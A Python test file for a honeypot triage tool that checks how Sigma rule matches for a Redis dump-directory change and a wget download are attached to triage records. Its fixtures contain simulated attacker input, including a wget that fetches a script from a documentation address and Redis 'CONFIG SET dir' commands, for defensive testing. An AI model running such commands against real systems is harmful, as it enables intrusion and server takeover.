"""Sigma rule matches on the triage record (``TriageRecord.rule_matches``): attached from the
rule match store by connection id, else by source address, protocol and window; nothing
else about the record, its judgement or the actions taken on it changes. Synthetic rules
and events, documentation addresses only."""

from __future__ import annotations

import datetime
import json
import uuid

import pytest
from agent_fakes import GOOD_TRIAGE, T0, FakeJsonLLM, ssh_session, trap_event, write_log
from test_triage_feeds import LATER, SRC, _outputs, redis_takeover, triage

from agents import rulematch, sessions, sigmamatch
from agents.rulematch import MatchReader, RulesSettings
from agents.triage import (
    RULE_MATCHES_MAX,
    RuleMatchInfo,
    digest,
    findings_lines,
    load_records,
    rule_match_infos,
    run_triage,
    with_rule_matches,
    write_record,
)

REDIS_ID = str(uuid.uuid5(uuid.NAMESPACE_URL, "winnie-test-redis"))
WGET_ID = str(uuid.uuid5(uuid.NAMESPACE_URL, "winnie-test-wget"))
RULES = [
    {"title": "Redis dump directory changed", "id": REDIS_ID, "author": "Example Author",
     "level": "high", "tags": ["attack.persistence", "attack.t1505"],
     "logsource": {"product": "redis"},
     "detection": {"keywords": ["CONFIG SET dir"], "condition": "keywords"}},
    {"title": "Download with wget", "id": WGET_ID, "level": "medium",
     "logsource": {"category": "process_creation", "product": "linux"},
     "detection": {"sel": {"CommandLine|contains": "wget "}, "condition": "sel"}},
]


@pytest.fixture(autouse=True)
def _public():
    from agents.addresses import public_for_tests

    with public_for_tests("198.51.100.0/24", "203.0.113.0/24", "2001:db8::/32"):
        yield


def _store(tmp_path, events, name="rules") -> MatchReader:
    """Run the match stage over ``events``; the reader of its store."""
    log = write_log(tmp_path / f"{name}.jsonl", events)
    state = tmp_path / f"{name}-state"
    rules = sigmamatch.SigmaRules([sigmamatch.compile_rules("test-sigma", RULES)])
    out = rulematch.run(RulesSettings(enabled=True), state, log, rules=rules, now=LATER)
    assert "error" not in out, out
    return MatchReader(rulematch.store_path(state))


def test_a_session_gets_its_matches_by_connection_id(tmp_path):
    events = (ssh_session("session-a", SRC, ["uname -a", "wget http://198.51.100.9/a.sh"]) +
              ssh_session("session-b", SRC, ["id"], start=5))
    reader = _store(tmp_path, events)
    log = write_log(tmp_path / "sessions.jsonl", events)
    run_triage(log, tmp_path / "reports", FakeJsonLLM(GOOD_TRIAGE), now=LATER,
               rule_matches=reader)
    records = [r for r in load_records(tmp_path / "reports") if r.kind == "session"]
    (a,) = [r for r in records if any("wget" in c for c in r.command_sample)]
    (b,) = [r for r in records if r is not a]
    assert [(m.rule_id, m.title, m.level, m.count, m.session) for m in a.rule_matches] == [
        (WGET_ID, "Download with wget", "medium", 1, "session-a")]
    assert b.rule_matches == []


def test_a_campaign_gets_its_matches_by_its_connections(tmp_path):
    reader = _store(tmp_path, redis_takeover())
    reports = triage(tmp_path, redis_takeover(), rule_matches=reader)
    (r,) = load_records(reports)
    (m,) = r.rule_matches
    assert (m.source_id, m.rule_id, m.author, m.techniques, m.kind, m.format) == (
        "test-sigma", REDIS_ID, "Example Author", ["T1505"], "event", "sigma")


def test_a_campaign_with_uncounted_connections_is_matched_by_source_and_window(tmp_path,
                                                                              monkeypatch):
    events = redis_takeover() + [
        trap_event("redis", "command", SRC, f"r{i}", minutes=1 + i,
                   data={"input": "CONFIG SET dir /tmp"}) for i in range(2, 5)]
    # Another address, the same rule: not this campaign's.
    events += [trap_event("redis", "command", "198.51.100.35", "x1", minutes=1,
                          data={"input": "CONFIG SET dir /tmp"})]
    reader = _store(tmp_path, events)
    monkeypatch.setattr(sessions, "MAX_CONNECTIONS_KEPT", 1)
    reports = triage(tmp_path, events, rule_matches=reader)
    (r,) = [x for x in load_records(reports) if x.src_ip == SRC]
    (m,) = r.rule_matches
    assert m.rule_id == REDIS_ID and m.count == 4


def test_the_lookup_asks_for_the_right_things():
    calls = []

    class Reader:
        def for_item(self, ids, **kw):
            calls.append((list(ids), kw))
            return []

    s = sessions.Session(session_id="sess-z", src_ip=SRC)
    from test_triage_feeds import rec

    record = rec()
    assert with_rule_matches(record, Reader(), s) is record
    assert calls[-1] == (["sess-z"], {})
    c = sessions.Campaign(campaign_id="c", protocol="redis", src_ip=SRC, window_start=T0,
                          window_end=LATER)
    c.connections = {"b", "a"}
    with_rule_matches(record, Reader(), c)
    assert calls[-1] == (["a", "b"], {"src_ip": "", "protocol": "redis", "start": T0,
                                      "end": LATER})
    c.extra_connections = 3
    with_rule_matches(record, Reader(), c)
    assert calls[-1][1]["src_ip"] == ""          # an address not proven is never looked up
    c.source_verified = True
    with_rule_matches(record, Reader(), c)
    assert calls[-1][1]["src_ip"] == SRC
    # A reader that fails leaves the record as it was.

    class Broken:
        def for_item(self, *a, **kw):
            raise RuntimeError("x")

    assert with_rule_matches(record, Broken(), c) is record
    assert with_rule_matches(record, None, c) is record


def test_infos_are_aggregated_validated_and_capped():
    good = {"source_id": "s", "format": "sigma", "kind": "event", "rule_id": REDIS_ID,
            "title": "t", "author": "", "level": "low", "techniques": [], "time": "",
            "session": "x"}
    infos = rule_match_infos([good, good, {**good, "title": "\x1b[2J", "source_id": "t"},
                              "junk", {**good, "format": "yara", "rule_id": WGET_ID}])
    assert [(i.rule_id, i.count) for i in infos] == [(REDIS_ID, 2)]
    many = [{**good, "rule_id": str(uuid.uuid4())} for _ in range(RULE_MATCHES_MAX + 10)]
    assert len(rule_match_infos(many)) == RULE_MATCHES_MAX
    with pytest.raises(ValueError):
        RuleMatchInfo(**{**good, "level": "urgent"})


def test_an_incomplete_match_is_kept_and_shown_as_its_own_signal(tmp_path):
    from agents.ui.api import SIGNAL_RE, rule_signal_id

    m = sigmamatch.incomplete_match({"time": "2026-11-01T12:00:00+00:00", "protocol": "ssh",
                                     "session": "c1", "src_ip": "198.51.100.7"}).as_dict()
    good = {"source_id": "s", "format": "sigma", "kind": "event", "rule_id": REDIS_ID,
            "title": "t", "author": "", "level": "low", "techniques": [], "time": "",
            "session": "x"}
    infos = rule_match_infos([m, m, good])
    assert [(i.kind, i.count) for i in infos] == [("incomplete", 2), ("event", 1)]
    # The ids go with the kind.
    for bad in ({**m, "kind": "event"}, {**good, "source_id": "", "rule_id": ""},
                {**m, "title": "something else"}):
        with pytest.raises(ValueError):
            RuleMatchInfo(**{k: v for k, v in bad.items() if k not in ("protocol", "src_ip")})
    assert rule_signal_id("", "") == "rule.incomplete"
    assert SIGNAL_RE.fullmatch("rule.incomplete")
    (record,) = load_records(triage(tmp_path, redis_takeover()))
    lines = findings_lines(record.model_copy(update={"rule_matches": infos}))
    assert f"{sigmamatch.INCOMPLETE_TITLE}, 2 events" in lines


def test_a_rule_match_changes_nothing_but_the_new_field(tmp_path):
    reader = _store(tmp_path, redis_takeover())
    plain = _outputs(tmp_path, "plain", None)
    matched = _outputs(tmp_path, "matched", None, rule_matches=reader)
    (a,), (b,) = plain["records"], matched["records"]
    assert a.rule_matches == [] and [m.rule_id for m in b.rule_matches] == [REDIS_ID]
    assert a == b.model_copy(update={"rule_matches": []})
    assert a.judgement.value == "MALICIOUS"
    assert plain["responded"]["runs"] and plain["calls"]
    for key in ("responded", "queue", "calls", "stix", "stix_out", "otx", "otx_out",
                "blocklists"):
        assert plain[key] == matched[key], key


def test_a_record_without_matches_is_written_as_before_and_reads_back(tmp_path):
    from test_triage_feeds import rec

    write_record(rec(), tmp_path / "a")
    (text,) = [p.read_text() for p in (tmp_path / "a").rglob("*.json")]
    assert "rule_matches" not in json.loads(text)
    info = RuleMatchInfo(source_id="s", format="sigma", kind="event", rule_id=REDIS_ID,
                         title="Redis dump directory changed", author="Example Author",
                         level="high", techniques=["T1505"], count=3)
    write_record(rec(rule_matches=[info]), tmp_path / "b")
    (back,) = load_records(tmp_path / "b")
    assert back.rule_matches == [info]


def test_the_digest_lists_the_match_with_its_author(tmp_path):
    from test_triage_feeds import rec

    info = RuleMatchInfo(source_id="s", format="sigma", kind="event", rule_id=REDIS_ID,
                         title="Redis dump directory changed", author="Example Author",
                         level="high", count=2)
    record = rec(rule_matches=[info], headline="Redis takeover", actions=["set the dump dir"])
    assert findings_lines(record) == [
        "rule Redis dump directory changed (by Example Author): high, 2 events"]
    write_record(record, tmp_path)
    text = digest(tmp_path, day=T0.date().isoformat(), dry_run=True)
    text = text if isinstance(text, str) else json.dumps(text)
    assert "rule Redis dump directory changed (by Example Author)" in text


def _cli(tmp_path, command, config, *extra):
    from agents.__main__ import run as cli_run

    cfg = tmp_path / "config.ini"
    cfg.write_text(config)
    log = tmp_path / "events.jsonl"
    if not log.exists():
        write_log(log, redis_takeover())
    return cli_run([*command, "--config", str(cfg), "--reports-dir", str(tmp_path / "reports"),
                    "--state-dir", str(tmp_path / "state"), "--log", str(log),
                    "--data-dir", str(tmp_path / "data"),
                    "--detections-dir", str(tmp_path / "detections"), "--no-llm", *extra])


@pytest.fixture
def loaded(monkeypatch):
    """The rule sources, as ``sigmamatch.load`` would give them: one source of RULES."""
    rules = sigmamatch.SigmaRules([sigmamatch.compile_rules("test-sigma", RULES)])
    rules.status = [{"source_id": "test-sigma", "stale": False, "fetched_at": None,
                     "last_error": False}]
    monkeypatch.setattr(sigmamatch, "load", lambda *a, **k: rules)
    return rules


def test_run_all_matches_before_triage_so_the_record_has_the_match(tmp_path, loaded):
    out = _cli(tmp_path, ["run-all"], "[rules]\nenabled = true\n")
    assert out["rules"]["stored"] == 1 and "error" not in out["rules"]
    (r,) = load_records(tmp_path / "reports")
    assert [m.rule_id for m in r.rule_matches] == [REDIS_ID]


def test_run_all_with_rules_off_runs_no_match(tmp_path, loaded):
    out = _cli(tmp_path, ["run-all"], "")
    assert "rules" not in out
    (r,) = load_records(tmp_path / "reports")
    assert r.rule_matches == []
    assert not (tmp_path / "state" / rulematch.STORE_FILE).exists()


def test_rules_match_and_status_commands(tmp_path, loaded):
    out = _cli(tmp_path, ["rules", "match"], "")
    assert out["rules"] == {"status": "disabled", "note": "[rules] enabled is off"}
    on = "[rules]\nenabled = true\n"
    out = _cli(tmp_path, ["rules", "match", "--dry-run"], on)
    assert out["rules"]["matches"] == 1 and out["rules"]["dry_run"]
    out = _cli(tmp_path, ["rules", "match"], on)
    assert out["rules"]["stored"] == 1 and out["rules"]["lag_bytes"] == 0
    out = _cli(tmp_path, ["rules", "status"], on)
    assert out["rules"]["sources"][0]["rules"] == 2
    assert "test-sigma: 2 loaded" in out["rules"]["text"]
    out = _cli(tmp_path, ["rules", "status"], "[rules]\nmax_rules = lots\n")
    assert out["rules"] == {"error": "[rules] max_rules must be a number"}


def test_the_window_bounds_the_source_lookup(tmp_path):
    events = redis_takeover()
    reader = _store(tmp_path, events)
    late = datetime.timedelta(days=3)
    found = reader.for_item([], src_ip=SRC, protocol="redis", start=T0 + late,
                            end=T0 + late + datetime.timedelta(hours=1))
    assert found == []
